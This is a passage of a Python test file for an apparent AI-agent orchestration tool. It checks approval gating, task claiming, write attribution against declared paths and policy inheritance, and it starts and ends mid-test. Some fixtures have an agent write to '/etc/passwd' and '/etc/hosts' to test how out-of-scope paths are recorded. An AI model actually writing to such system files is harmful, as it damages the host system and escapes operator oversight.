    snap = store.snapshot()
    rec = snap.get(CHILD)
    assert rec is not None
    assert rec.state is AgentState.DONE
    assert rec.ended_at == 7.0
    assert [p.id for p in snap.approvals] == ["late"]


def test_a_finished_node_holding_an_approval_owes_only_that_approval() -> None:
    """
    The second of the two constructions ``_needs_you`` rests on.

    A live node carrying an approval is held in AWAITING_APPROVAL by the pending
    guard, which is what keeps the three obligation kinds apart. A node whose end was
    declared is not held there -- it stays DONE -- so the exclusivity has to come from
    somewhere else, and it comes from DONE being a state neither QuestionPending nor
    SessionFailed reads. Pinning it here because the alternative is an invariant that
    holds only as long as nobody adds a fourth kind keyed on a terminal state.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    store.apply(AgentFinished(CHILD, AgentState.DONE, ended_at=7.0))
    store.apply(ApprovalRequested(CHILD, pending(CHILD, "late")))
    # Nothing may relabel it into a state another kind would also claim.
    store.apply(StateChanged(CHILD, AgentState.AWAITING_INPUT, topic="anything"))

    owed = [o for o in store.snapshot().needs_you if o.node == CHILD]
    assert [type(o) for o in owed] == [ApprovalNeeded]


def test_resolving_a_late_approval_cannot_revive_a_finished_agent() -> None:
    """
    Reachable two ways, both after the end: the CLI's per-hook timeout cancels the
    gate, and Bridge.stop rejects every parked approval at shutdown. Both resolve
    unapproved, which is the branch that sets THINKING.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    store.apply(AgentFinished(CHILD, AgentState.DONE, ended_at=7.0))
    store.apply(ApprovalRequested(CHILD, pending(CHILD, "late")))
    store.apply(ApprovalResolved(CHILD, "late", approved=False, reason="shutting down"))

    snap = store.snapshot()
    rec = snap.get(CHILD)
    assert rec is not None
    assert rec.state is AgentState.DONE
    assert rec.ended_at == 7.0
    assert rec.pending == ()
    assert snap.any_active is False


def test_an_approval_still_parks_a_live_node() -> None:
    """The latch must not reach a node that has not ended."""
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(ApprovalRequested(ROOT, pending(ROOT, "p1")))
    assert store.snapshot().nodes[ROOT].state is AgentState.AWAITING_APPROVAL

    store.apply(ApprovalResolved(ROOT, "p1", approved=False))
    assert store.snapshot().nodes[ROOT].state is AgentState.THINKING


# -- the clock every obligation's wait is measured against ---------------------


def test_an_approval_and_a_question_are_aged_and_sorted_on_one_clock() -> None:
    """
    ``Obligation.since`` is a ``time.monotonic()`` reading whichever kind carries it.

    The three kinds source it from three different fields -- an approval from
    ``PendingApproval.requested_at``, a question from ``AgentRecord.state_since``, a
    failure from ``ended_at`` -- and they are subtracted from one frame clock and
    sorted into one list. Fixing the pair of instants here rather than sampling a
    clock is what makes the sort assertion mean age rather than insertion order.
    """
    frame = 4_000.0
    parked_at = frame - 21_600.0  # six hours before the frame being rendered
    asked_at = frame - 60.0

    store = Store()
    # OTHER is spawned first, so it leads the tree order the walk follows. The sort
    # assertion below is the only thing that can put the older obligation on top, and
    # dropping the sort leaves this list in the opposite order.
    store.apply(spawn(OTHER), now=parked_at)
    store.apply(spawn(ROOT), now=parked_at)
    store.apply(StateChanged(OTHER, AgentState.AWAITING_INPUT), now=asked_at)
    store.apply(ApprovalRequested(ROOT, pending(ROOT, "parked", at=parked_at)), now=asked_at)

    owed = store.snapshot().needs_you
    ages = {o.node: frame - o.since for o in owed}
    assert ages[ROOT] == pytest.approx(21_600.0)
    assert ages[OTHER] == pytest.approx(60.0)
    # Oldest first, so the six-hour park outranks the one-minute question.
    assert [o.node for o in owed] == [ROOT, OTHER]


def test_every_parked_call_is_stamped_from_the_monotonic_clock() -> None:
    """
    Read over the source because no runtime seam can enforce it.

    ``requested_at`` is supplied by whoever constructs a ``PendingApproval``, and the
    store applies the record it is handed rather than restamping it -- restamping
    would tie an approval's age to when the UI thread got round to draining, which
    collapses to zero for every call queued behind a stalled frame loop, which is the
    one case the age is being read for. So the clock has to be right where it is
    taken, and this is the only place that can say so. ``time.time()`` here is not a
    loud failure: it renders as "0s" and sorts last.

    One other stamp is allowed, at one site: ``_restored_calls`` in
    ``fleetsync.py``, which translates the wall time a call was parked at, read
    back from its session's file, onto this process's monotonic clock
    (``clock.monotonic_at(entry["at"] - entry["waited"])``). That call was parked
    by an earlier process, so ``time.monotonic()`` would age it from the
    restart. The site, its function and the expression are all pinned: the
    translation anywhere else, or of anything but the file's own times --
    ``clock.monotonic_at(time.monotonic())`` -- is as wrong as ``time.time()``.
    """
    root = pathlib.Path(__file__).resolve().parent.parent / "pptmstr"
    wrong: list[str] = []
    sites = 0
    translated: list[str] = []
    for path in sorted(root.rglob("*.py")):
        tree = ast.parse(path.read_text(), filename=str(path))
        for name, call in _calls_by_function(tree, "<module>"):
            if not (isinstance(call.func, ast.Name) and call.func.id == "PendingApproval"):
                continue
            stamp = next((k.value for k in call.keywords if k.arg == "requested_at"), None)
            if stamp is None:
                continue
            sites += 1
            said = ast.unparse(stamp)
            if said == "time.monotonic()":
                continue
            if _RESTORED_STAMP == (path.name, name, said):
                translated.append(f"{path.name}:{name}")
                continue
            wrong.append(f"{path.name}:{call.lineno} in {name}: requested_at={said}")

    assert sites, "no PendingApproval construction found -- this pin has gone blind"
    assert not wrong, "requested_at must be time.monotonic(): " + "; ".join(wrong)
    assert translated == ["fleetsync.py:_restored_calls"], translated


def _calls_by_function(node: ast.AST, name: str) -> Iterator[tuple[str, ast.Call]]:
    """Every call under ``node``, with the name of the innermost function holding it."""
    for child in ast.iter_child_nodes(node):
        if isinstance(child, ast.FunctionDef | ast.AsyncFunctionDef):
            yield from _calls_by_function(child, child.name)
            continue
        if isinstance(child, ast.Call):
            yield name, child
        yield from _calls_by_function(child, name)


# The one stamp ``test_every_parked_call_is_stamped_from_the_monotonic_clock``
# allows besides ``time.monotonic()``: file, function, and the expression as
# ``ast.unparse`` writes it.
_RESTORED_STAMP = (
    "fleetsync.py",
    "_restored_calls",
    "clock.monotonic_at(entry['at'] - entry['waited'])",
)


# -- a lead waiting on its workers -----------------------------------------------


def test_supervising_does_not_hold_the_render_loop_at_full_speed() -> None:
    """
    A supervising lead is doing nothing itself; its workers are.

    Those workers are separate nodes carrying their own active states, so a fan-out
    with anything running in it already holds the loop at full speed through them --
    counting the lead as well would count the same work twice. And a fan-out where
    every worker is itself parked at the gate is a tree that should idle, which is
    I8 as a CPU number rather than a claim.
    """
    assert not AgentState.SUPERVISING.is_active
    assert not AgentState.SUPERVISING.is_terminal


def test_a_supervising_lead_does_not_make_the_tree_look_busy() -> None:
    """
    ``any_active`` drives idling for the whole application, so the property above
    has to hold through the projection and not only on the enum.
    """
    store = Store()
    store.apply(spawn(ROOT), now=1.0)
    store.apply(StateChanged(ROOT, AgentState.SUPERVISING), now=2.0)

    assert store.snapshot().any_active is False


def test_a_supervising_lead_is_kept_busy_by_a_worker_that_is_working() -> None:
    """
    The other half: the loop must stay hot while the fan-out is actually running,
    and it does so through the workers rather than through the lead.
    """
    store = Store()
    store.apply(spawn(ROOT), now=1.0)
    store.apply(spawn(CHILD, ROOT), now=1.0)
    store.apply(StateChanged(ROOT, AgentState.SUPERVISING), now=2.0)
    store.apply(StateChanged(CHILD, AgentState.THINKING), now=2.0)

    assert store.snapshot().any_active is True


def test_a_supervising_lead_can_be_moved_off_the_state_like_any_other() -> None:
    """
    SUPERVISING is not terminal and nothing in the store treats it specially, so the
    turn-over state that follows the wait has to land. A state that stuck would leave
    a finished fan-out reading as one still in progress -- with a composer promising
    an answer that will never come.
    """
    store = Store()
    store.apply(spawn(ROOT), now=1.0)
    store.apply(StateChanged(ROOT, AgentState.SUPERVISING), now=2.0)
    store.apply(StateChanged(ROOT, AgentState.AWAITING_INPUT, topic=AWAITING_TOPIC), now=3.0)

    rec = store.snapshot().nodes[ROOT]
    assert rec.state is AgentState.AWAITING_INPUT
    assert rec.state_since == 3.0


# -- what the resolved approval leaves behind ---------------------------------

# One file, one hunk, two lines in and one out. The ``---``/``+++`` headers are the
# hazard the counter has to survive: they start with the content markers, so a
# counter that tests for those first reads this as three added and two removed.
ONE_FILE_DIFF = """--- a/pptmstr/store.py
+++ b/pptmstr/store.py
@@ -1,3 +1,4 @@
 unchanged
-gone
+new
+also new
"""


def writing(
    node: NodeId,
    pid: str = "p1",
    *,
    diff: str | None = ONE_FILE_DIFF,
    tool: str = "Write",
    args: dict[str, object] | None = None,
) -> PendingApproval:
    return PendingApproval(
        id=pid,
        node=node,
        tool_name=tool,
        tool_use_id="tu-1",
        raw_args={"file_path": "pptmstr/store.py", "content": "hi"} if args is None else args,
        summary="Write pptmstr/store.py",
        requested_at=1.0,
        diff=diff,
    )


def board(
    store: Store,
    *,
    claimer: NodeId | None = CHILD,
    task_id: str = "t1",
    touches: tuple[str, ...] = (),
) -> None:
    """
    A declared task, claimed by ``claimer`` unless that is None.
    """
    store.apply(TaskDeclared(Task(id=task_id, title="do a thing", touches=touches), node_id=ROOT))
    if claimer is not None:
        store.apply(TaskClaimRequested(claimer, request_id=f"k-{task_id}", task_id=task_id))


def test_count_diff_lines_does_not_read_the_headers_as_changed_lines() -> None:
    assert count_diff_lines(ONE_FILE_DIFF) == (2, 1)


def test_count_diff_lines_of_nothing_is_zero_rather_than_an_error() -> None:
    """
    Bash and the network tools park with ``diff=None``, and that is the majority of
    what an agent does. Raising here would make the reducer's most ordinary case the
    one that throws.
    """
    assert count_diff_lines(None) == (0, 0)
    assert count_diff_lines("") == (0, 0)


def test_a_deleted_horizontal_rule_is_a_removal_and_not_a_header() -> None:
    """
    Why the counter tracks hunk budgets instead of classifying by leading character.
    ``difflib`` prefixes a removed line with ``-``, so deleting the ``---`` rule that
    every planning record in this repository uses emits the physical line ``----``.
    A ``startswith("---")`` test reads that as a file header and loses the removal.
    """
    rule = "--- a/notes/x.md\n+++ b/notes/x.md\n@@ -1,3 +1,2 @@\n heading\n----\n body\n"
    assert count_diff_lines(rule) == (0, 1)


def test_an_approved_write_leaves_its_path_and_counts_on_the_task_its_writer_holds() -> None:
    """
    The whole point: ``PendingApproval.diff`` is dropped from ``pending`` in this
    arm, and after the write lands there is no snapshot it can be recomputed from.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    assert store.snapshot().tasks["t1"].writes == ApprovedWrites(
        paths=("pptmstr/store.py",), lines_added=2, lines_removed=1
    )


def test_one_file_written_three_times_is_one_path_and_three_writes_of_lines() -> None:
    """
    Paths merge as a set and lines sum. Counting an integer per approval instead
    would report this as three files, and the operator-facing line would read
    "wrote 3 files" for one file touched three times.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    for pid in ("p1", "p2", "p3"):
        store.apply(ApprovalRequested(CHILD, writing(CHILD, pid)))
        store.apply(ApprovalResolved(CHILD, pid, approved=True))

    assert store.snapshot().tasks["t1"].writes == ApprovedWrites(
        paths=("pptmstr/store.py",), lines_added=6, lines_removed=3
    )


def test_a_writer_holding_no_task_accumulates_nowhere_and_raises_nothing() -> None:
    """
    A lead editing a file outside any claimed task is ordinary, not an error. There
    is no task to hang the measurement on and none is invented.
    """
    store = Store()
    store.apply(spawn(ROOT))
    board(store, claimer=None)
    store.apply(ApprovalRequested(ROOT, writing(ROOT)))
    store.apply(ApprovalResolved(ROOT, "p1", approved=True))

    snap = store.snapshot()
    assert snap.tasks["t1"].writes == ApprovedWrites()
    assert snap.unattributed_writes == 0
    assert snap.nodes[ROOT].pending == ()


def test_a_write_by_one_worker_does_not_land_on_another_workers_task() -> None:
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store, claimer=CHILD, task_id="mine")
    board(store, claimer=None, task_id="theirs")
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    assert store.snapshot().tasks["theirs"].writes == ApprovedWrites()


def test_a_node_holding_two_open_tasks_attributes_its_write_to_neither() -> None:
    """
    Nothing in the snapshot says which of two claimed tasks a write was for, so
    neither gets it and the ambiguity is counted instead. Guessing by declaration
    order would put a made-up attribution into the one series this measures.

    A non-zero count here is a reading about the board rather than the writer: "one
    task at a time" is prose in ``templates.py`` that ``_pick_claim`` does not
    enforce, and this is what makes a breach of it visible instead of silent.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store, claimer=CHILD, task_id="first")
    board(store, claimer=CHILD, task_id="second")
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    snap = store.snapshot()
    assert snap.tasks["first"].writes == ApprovedWrites()
    assert snap.tasks["second"].writes == ApprovedWrites()
    assert snap.unattributed_writes == 1


def test_the_ambiguity_count_survives_later_intents() -> None:
    """
    The counter is carried through every reduction rather than recomputed, so an
    unrelated intent afterwards must not reset it. Without this the field reads zero
    forever and is indistinguishable from an ambiguity that never fired.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store, claimer=CHILD, task_id="first")
    board(store, claimer=CHILD, task_id="second")
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))
    store.apply(TopicChanged(CHILD, "something else"))

    assert store.snapshot().unattributed_writes == 1


def test_a_refused_approval_accumulates_nothing() -> None:
    """
    Nothing was written, so there is nothing to count. The diff on the record
    describes a write that never happened.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=False))

    assert store.snapshot().tasks["t1"].writes == ApprovedWrites()


def test_the_line_counts_are_what_the_operator_reviewed_not_what_reaches_disk() -> None:
    """
    An operator who rewrites a parked call's content before approving it resolves an
    approval whose diff was rendered from the arguments as parked. The line counts
    therefore describe the reviewed call. They cannot be recomputed in the reducer:
    the "before" text came off the disk at park time and this arm does no IO.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(
        ApprovalResolved(
            CHILD,
            "p1",
            approved=True,
            edited_args={"file_path": "pptmstr/store.py", "content": "something else entirely"},
        )
    )

    assert store.snapshot().tasks["t1"].writes == ApprovedWrites(
        paths=("pptmstr/store.py",), lines_added=2, lines_removed=1
    )


def test_an_edited_path_is_the_one_recorded() -> None:
    """
    The line counts are an approximation on an edited call; the path is not.
    ``driver._park`` names correcting a wrong path as the first reason
    edit-then-approve exists, so taking the path from ``raw_args`` would name the
    file the operator rejected and miss the one they redirected the write to.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(
        ApprovalResolved(
            CHILD,
            "p1",
            approved=True,
            edited_args={"file_path": "pptmstr/board.py"},
        )
    )

    assert store.snapshot().tasks["t1"].writes.paths == ("pptmstr/board.py",)


def test_a_bash_resolution_records_neither_a_path_nor_lines() -> None:
    """
    Bash names no file and parks with no diff, so it measures nothing. **That is not
    evidence of compliance** -- a heredoc writing a file is invisible here and always
    will be. A clean record over a session of Bash calls has earned nothing.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(
        ApprovalRequested(
            CHILD, writing(CHILD, diff=None, tool="Bash", args={"command": "echo hi > f"})
        )
    )
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    assert store.snapshot().tasks["t1"].writes == ApprovedWrites()


def test_a_notebook_edit_records_its_path_and_no_lines() -> None:
    """
    ``NotebookEdit`` carries ``notebook_path`` rather than ``file_path`` and
    ``render_diff`` returns None for it. Reading only ``file_path`` would record a
    notebook write as no write at all; the lines are simply a lower bound.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(
        ApprovalRequested(
            CHILD,
            writing(CHILD, diff=None, tool="NotebookEdit", args={"notebook_path": "notes/x.ipynb"}),
        )
    )
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    assert store.snapshot().tasks["t1"].writes == ApprovedWrites(paths=("notes/x.ipynb",))


def test_an_absolute_write_under_the_agents_cwd_is_recorded_relative() -> None:
    """
    A declaration is relative to the session's directory by construction; a write path
    is whatever the model passed. The two are put in the same units through the
    agent's own cwd so the comparison in ``wrote_outside_declaration`` is on the same
    footing.
    """
    store = Store()
    store.apply(dataclasses.replace(spawn(ROOT), cwd="/home/w/repo"))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(
        ApprovalRequested(
            CHILD, writing(CHILD, args={"file_path": "/home/w/repo/pptmstr/store.py"})
        )
    )
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    writes = store.snapshot().tasks["t1"].writes
    assert writes.paths == ("pptmstr/store.py",)
    assert writes.unplaced == ()


def test_an_absolute_write_outside_the_cwd_is_unplaced_rather_than_divergent() -> None:
    """
    A path that cannot be put in the declaration's units is held apart from one that
    can. Reporting a units mismatch as a write outside the declaration would be a
    false accusation, and it is the failure this split exists to prevent.
    """
    store = Store()
    store.apply(dataclasses.replace(spawn(ROOT), cwd="/home/w/repo"))
    store.apply(spawn(CHILD, ROOT))
    board(store, touches=("pptmstr/store.py",))
    store.apply(ApprovalRequested(CHILD, writing(CHILD, args={"file_path": "/etc/hosts"})))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    task = store.snapshot().tasks["t1"]
    assert task.writes.paths == ()
    assert task.writes.unplaced == ("/etc/hosts",)
    assert task.wrote_outside_declaration() == ()


def test_a_write_inside_the_declaration_does_not_diverge() -> None:
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store, touches=("pptmstr/store.py", "tests/test_store.py"))
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    assert store.snapshot().tasks["t1"].wrote_outside_declaration() == ()


def test_a_write_outside_the_declaration_is_named() -> None:
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store, touches=("pptmstr/board.py",))
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    assert store.snapshot().tasks["t1"].wrote_outside_declaration() == ("pptmstr/store.py",)


def test_a_task_that_declared_nothing_diverges_from_nothing() -> None:
    """
    Empty ``touches`` is the absence of a declaration, not a declaration of no files.
    Reading it the other way puts every write by such a task out of scope and lights
    the affordance on every row that never declared, which is most of them.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    assert store.snapshot().tasks["t1"].wrote_outside_declaration() == ()


def test_a_completed_task_stops_collecting_its_claimers_writes() -> None:
    """
    ``TaskCompleted`` keeps ``claimed_by``, so the state is the only thing that says
    the work is still open. A worker that keeps writing afterwards is no longer
    writing for that task, and counting it would grow a finished measurement.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(TaskCompleted(CHILD, "t1", at=5.0))
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    snap = store.snapshot()
    assert snap.tasks["t1"].writes == ApprovedWrites()
    assert snap.unattributed_writes == 0


def test_a_stale_resolution_counts_nothing_twice() -> None:
    """
    A double click resolves an approval that has already left ``pending``. The arm
    returns before it measures, so the counts cannot be applied a second time.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))
    board(store)
    store.apply(ApprovalRequested(CHILD, writing(CHILD)))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    assert store.snapshot().tasks["t1"].writes == ApprovedWrites(
        paths=("pptmstr/store.py",), lines_added=2, lines_removed=1
    )


# -- writes and declarations share a base (2026-09-04-two-mainline-defects, defect 1)


def test_a_session_measures_against_the_directory_it_was_launched_in() -> None:
    """
    The two halves named in the same units, which is the whole of the defect.

    ``bus.declare_task`` and ``templates.lead_briefing`` tell every lead that
    ``touches`` is relative to the directory the session was launched in, and this is
    that session: launched in ``repo/pptmstr``, declaring ``store.py``, writing
    ``repo/pptmstr/store.py``. A base that still climbed to the checkout would record
    ``pptmstr/store.py`` here and read a compliant agent as having written a file its
    task never named.
    """
    store = Store()
    launched = "/home/w/repo/pptmstr"
    store.apply(dataclasses.replace(spawn(ROOT), cwd=launched, session_base=launched))
    store.apply(spawn(CHILD, ROOT))
    board(store, touches=("store.py",))
    store.apply(
        ApprovalRequested(
            CHILD,
            writing(CHILD, args={"file_path": "/home/w/repo/pptmstr/store.py", "content": "hi"}),
        )
    )
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    task = store.snapshot().tasks["t1"]
    assert task.writes.paths == ("store.py",)
    assert task.wrote_outside_declaration() == ()


def test_a_write_from_a_subdirectory_is_recorded_in_the_declarations_units() -> None:
    """
    A record whose ``cwd`` sits below its base still measures against the base.

    No launch builds that pair today -- ``LauncherState.spec`` resolves both from the
    same directory -- so it is constructed here directly. The reducer accepts the pair
    from any emitter and ``relative_write`` takes the two separately, so the branch is
    live code whichever way a record reaches it, and the agent here does exactly what
    it declared: without the base the write would be recorded as ``store.py`` and read
    as a file the task never named.
    """
    store = Store()
    store.apply(
        dataclasses.replace(spawn(ROOT), cwd="/home/w/repo/pptmstr", session_base="/home/w/repo")
    )
    store.apply(
        dataclasses.replace(
            spawn(CHILD, ROOT), cwd="/home/w/repo/pptmstr", session_base="/home/w/repo"
        )
    )
    board(store, touches=("pptmstr/store.py",))
    store.apply(
        ApprovalRequested(
            CHILD,
            writing(CHILD, args={"file_path": "/home/w/repo/pptmstr/store.py", "content": "hi"}),
        )
    )
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    task = store.snapshot().tasks["t1"]
    assert task.writes.paths == ("pptmstr/store.py",)
    assert task.wrote_outside_declaration() == ()


def test_a_relative_write_from_a_subdirectory_is_rebased_onto_the_base() -> None:
    """
    The half a base alone does not fix. An absolute path only needs the base chopped
    off the front; a relative one was typed against the agent's ``cwd`` and has to be
    carried up to the base before it means the same file.

    A relative write path is read as relative to the agent's ``cwd``, which is what a
    path in a tool call means everywhere else. It is ambiguous in principle -- the same
    string could be meant from the base -- and unambiguous in practice, because
    ``Write`` and ``Edit`` take an absolute ``file_path`` and this branch exists for
    totality rather than for a shape the CLI sends.
    """
    store = Store()
    store.apply(
        dataclasses.replace(spawn(ROOT), cwd="/home/w/repo/pptmstr", session_base="/home/w/repo")
    )
    store.apply(
        dataclasses.replace(
            spawn(CHILD, ROOT), cwd="/home/w/repo/pptmstr", session_base="/home/w/repo"
        )
    )
    board(store, touches=("pptmstr/store.py",))
    store.apply(
        ApprovalRequested(CHILD, writing(CHILD, args={"file_path": "store.py", "content": "hi"}))
    )
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    task = store.snapshot().tasks["t1"]
    assert task.writes.paths == ("pptmstr/store.py",)
    assert task.wrote_outside_declaration() == ()


def test_a_write_above_the_base_is_unplaced_rather_than_a_divergence() -> None:
    """
    A path that climbs out of the base has no spelling in the declaration's units, so
    there is nothing to compare it against. ``unplaced`` says that; naming it as
    out-of-declaration would accuse an agent on the strength of a ruler that does not
    reach.
    """
    store = Store()
    store.apply(
        dataclasses.replace(spawn(ROOT), cwd="/home/w/repo/pptmstr", session_base="/home/w/repo")
    )
    store.apply(
        dataclasses.replace(
            spawn(CHILD, ROOT), cwd="/home/w/repo/pptmstr", session_base="/home/w/repo"
        )
    )
    board(store, touches=("pptmstr/store.py",))
    store.apply(
        ApprovalRequested(CHILD, writing(CHILD, args={"file_path": "/etc/passwd", "content": "hi"}))
    )
    store.apply(ApprovalResolved(CHILD, "p1", approved=True))

    task = store.snapshot().tasks["t1"]
    assert task.writes.paths == ()
    assert task.writes.unplaced == ("/etc/passwd",)
    assert task.wrote_outside_declaration() == ()


def test_a_subagent_inherits_the_base_its_parent_was_launched_with() -> None:
    """
    The pair travels together. A sub-agent measured against a different base than the
    session it runs inside would report divergences that are only a change of ruler.
    """
    store = Store()
    store.apply(
        dataclasses.replace(spawn(ROOT), cwd="/home/w/repo/pptmstr", session_base="/home/w/repo")
    )
    store.apply(spawn(CHILD, ROOT))

    child = store.snapshot().nodes[CHILD]
    assert child.cwd == "/home/w/repo/pptmstr"
    assert child.session_base == "/home/w/repo"


# -- a session's record says which policy it is under


def test_a_session_announced_without_a_policy_reads_as_strict() -> None:
    """
    The default the whole adoption argument rests on. ``classify`` defaults to
    STRICT and ``AgentSession`` defaults to STRICT, so a record that defaulted to
    anything else would describe a gate nothing in this repository applies.
    """
    store = Store()
    store.apply(spawn(ROOT))

    assert store.snapshot().nodes[ROOT].policy is Policy.STRICT


def test_a_subagent_of_an_under_gated_session_reads_as_under_gated() -> None:
    """
    The record must agree with the gate. ``driver._policy_for`` takes the agent_id
    and declines to branch on it, so a sub-agent's Bash calls are classified against
    its session's allowlist -- and a sub-agent row showing STRICT under an
    AUTONOMOUS session would tell a supervising operator that calls are being
    reviewed when they are being auto-approved. A reassurance that is not true is
    worse than showing nothing.
    """
    store = Store()
    store.apply(dataclasses.replace(spawn(ROOT), policy=Policy.AUTONOMOUS))
    store.apply(spawn(CHILD, ROOT))

    assert store.snapshot().nodes[CHILD].policy is Policy.AUTONOMOUS


def test_inheritance_does_not_widen_a_strict_session() -> None:
    """
    The other direction, which the AUTONOMOUS case alone cannot distinguish: a
    resolution that reached for the parent unconditionally and one that reached for
    it only when the intent is silent agree here and only here.
    """
    store = Store()
    store.apply(spawn(ROOT))
    store.apply(spawn(CHILD, ROOT))

    assert store.snapshot().nodes[CHILD].policy is Policy.STRICT


def test_a_stated_policy_survives_an_under_gated_parent() -> None:
    """
    An announce that names STRICT under an AUTONOMOUS parent keeps STRICT. The
    resolution reads "None means inherit", and this is the case that tells that apart
    from "the tighter value means inherit" -- a distinction that turns on ``Policy``
    members being truthy, which is a property of the enum and not of this arm.
    """
    store = Store()
    store.apply(dataclasses.replace(spawn(ROOT), policy=Policy.AUTONOMOUS))
    store.apply(dataclasses.replace(spawn(CHILD, ROOT), policy=Policy.STRICT))

    assert store.snapshot().nodes[CHILD].policy is Policy.STRICT


def test_a_recovered_node_is_shown_under_the_policy_that_judged_its_call() -> None:
    """
    The placeholder built for an approval from an unannounced agent is the node most
    likely to be misread, because it exists only when the spawn hook did not fire.
    The approval that built it was classified under the session's policy, so leaving
    it at STRICT would show a tighter gate than the one that just judged it.
    """
    store = Store()
    store.apply(dataclasses.replace(spawn(ROOT), policy=Policy.AUTONOMOUS))
    store.apply(ApprovalRequested(CHILD, pending(CHILD)))

    assert store.snapshot().nodes[CHILD].policy is Policy.AUTONOMOUS


# -- releasing a task is not a no-op for the agent that released it ---------------
#
# Measured against the tree: release t1, call bare claim_task, and t1 comes straight
# back, because releasing does not change a task's age and nothing recorded who gave
# it up. Two agents can hold that between them indefinitely and neither can see it
# from its own transcript -- each sees an ordinary claim of an ordinary task.


def _two_tasks() -> Store:
    store = Store()
    store.apply(TaskDeclared(Task(id="t1", title="reviewer work", declared_at=0.0), ROOT))
    store.apply(TaskDeclared(Task(id="t2", title="builder work", declared_at=1.0), ROOT))
    return store


def test_a_bare_claim_does_not_hand_back_the_task_this_node_just_released() -> None:
    """
    The loop, closed. `t1` is the oldest and stays the oldest; what changes is that
    the agent which declined it is no longer offered it.
    """
    store = _two_tasks()
    store.apply(TaskClaimRequested(ROOT, request_id="k1"))
    store.apply(TaskReleased(ROOT, "t1", request_id="x1"))

    store.apply(TaskClaimRequested(ROOT, request_id="k2"))

    tasks = store.snapshot().tasks
    assert tasks["t2"].claimed_by == ROOT
    assert tasks["t1"].claimed_by is None
    assert tasks["t1"].state is TaskState.PENDING


def test_a_released_task_is_still_there_for_everyone_else() -> None:
    """
    The property that keeps this from trading a livelock for a lost task. One
    agent's refusal is not the board's, and the released task is still the oldest
    claimable thing for any other node.
    """
    store = _two_tasks()
    store.apply(TaskClaimRequested(ROOT, request_id="k1"))
    store.apply(TaskReleased(ROOT, "t1", request_id="x1"))

    store.apply(TaskClaimRequested(CHILD, request_id="k2"))

    assert store.snapshot().tasks["t1"].claimed_by == CHILD


def test_the_releaser_can_still_take_it_back_by_naming_it() -> None:
    """
    The asymmetry, and the reason no task is ever unreachable. Naming the id is an
    agent saying it means this one -- a second thought, a blocker cleared, or the
    spec re-read -- and the skip applies only to the claim that did not choose.
    """
    store = _two_tasks()
    store.apply(TaskClaimRequested(ROOT, request_id="k1"))
    store.apply(TaskReleased(ROOT, "t1", request_id="x1"))

    store.apply(TaskClaimRequested(ROOT, request_id="k2", task_id="t1"))

    assert store.snapshot().tasks["t1"].claimed_by == ROOT


def test_a_board_every_agent_has_declined_answers_nothing_rather_than_looping() -> None:
    """
    The end state, named so it is a decision rather than a surprise: when every
    claimable task has been declined by the asking node, a bare claim wins nothing
    and the tasks stay PENDING on the board for another agent or for a claim by id.
    That is the honest answer -- the alternative is handing back work the agent has
    already said it will not do.
    """
    store = _two_tasks()
    for request, task in (("k1", "t1"), ("k2", "t2")):
        store.apply(TaskClaimRequested(ROOT, request_id=request, task_id=task))
        store.apply(TaskReleased(ROOT, task, request_id=f"x-{task}"))

